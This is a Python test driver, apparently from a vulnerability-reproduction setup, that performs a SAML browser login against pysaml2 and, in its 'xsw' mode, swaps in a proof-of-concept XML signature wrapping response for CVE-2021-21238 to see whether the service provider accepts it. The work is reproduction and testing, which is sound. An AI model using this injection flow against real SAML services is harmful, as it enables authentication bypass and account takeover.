"""Stdlib SAML SP-initiated browser driver for the pysaml2 XSW case (CVE-2021-21238).
Logs in at the own pysaml2 IdP (conforming) or injects the fix-commit PoC fixture (attack),
all through the MSC Logger proxy. T4/AppAccess is followed only if the SP accepted the Response.
Usage: saml_browser.py --proxy URL --sp URL --login /login --acs /acs --app /app
                       --transform none|xsw --fixture PATH"""
import sys, re, html, base64, urllib.request, urllib.parse, http.cookiejar
a=sys.argv[1:]
def opt(n,d=None): return a[a.index(n)+1] if n in a else d
PROXY=opt('--proxy'); SP=opt('--sp'); LOGIN=opt('--login','/login'); ACS=opt('--acs','/acs'); APP=opt('--app','/app')
TRANSFORM=opt('--transform','none'); FIXTURE=opt('--fixture')
cj=http.cookiejar.CookieJar()
handlers=[urllib.request.HTTPCookieProcessor(cj)]
if PROXY: handlers.append(urllib.request.ProxyHandler({'http':PROXY}))
op=urllib.request.build_opener(*handlers)
class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self,*x): return None
def req(url,data=None):
    r=urllib.request.Request(url,data=data.encode() if isinstance(data,str) else data,method='POST' if data is not None else 'GET')
    try:
        resp=op.open(r,timeout=30); code=resp.getcode(); body=resp.read().decode('utf-8','replace'); loc=resp.headers.get('Location')
    except urllib.error.HTTPError as e:
        code=e.code; body=e.read().decode('utf-8','replace'); loc=e.headers.get('Location')
    return code,body,loc
def follow(url,data=None,hops=12):
    code=body=loc=None
    for _ in range(hops):
        code,body,loc=req(url,data); data=None
        print('  %s %s'%(code,urllib.parse.urlparse(url).path))
        if not loc: break
        url=urllib.parse.urljoin(url,loc)
    return code,body,url
# 1. /login -> IdP /sso -> auto-post form
code,body,url=follow(SP+LOGIN)
m=re.search(r'action="([^"]+)"',body); 
f=dict(re.findall(r'name="([^"]+)"\s+value="([^"]*)"',body))
f={k:html.unescape(v) for k,v in f.items()}
assert 'SAMLResponse' in f, 'no SAMLResponse form: '+body[:200]
action=html.unescape(m.group(1))
if TRANSFORM=='xsw':
    f['SAMLResponse']=base64.b64encode(open(FIXTURE,'rb').read()).decode()
data=urllib.parse.urlencode(f)
# 2. POST to ACS (action already points at SP acs), follow to /app only if accepted
code,body,url=follow(action,data)
print('outcome:',code,urllib.parse.urlparse(url).path,re.sub(r'\s+',' ',body)[:140])
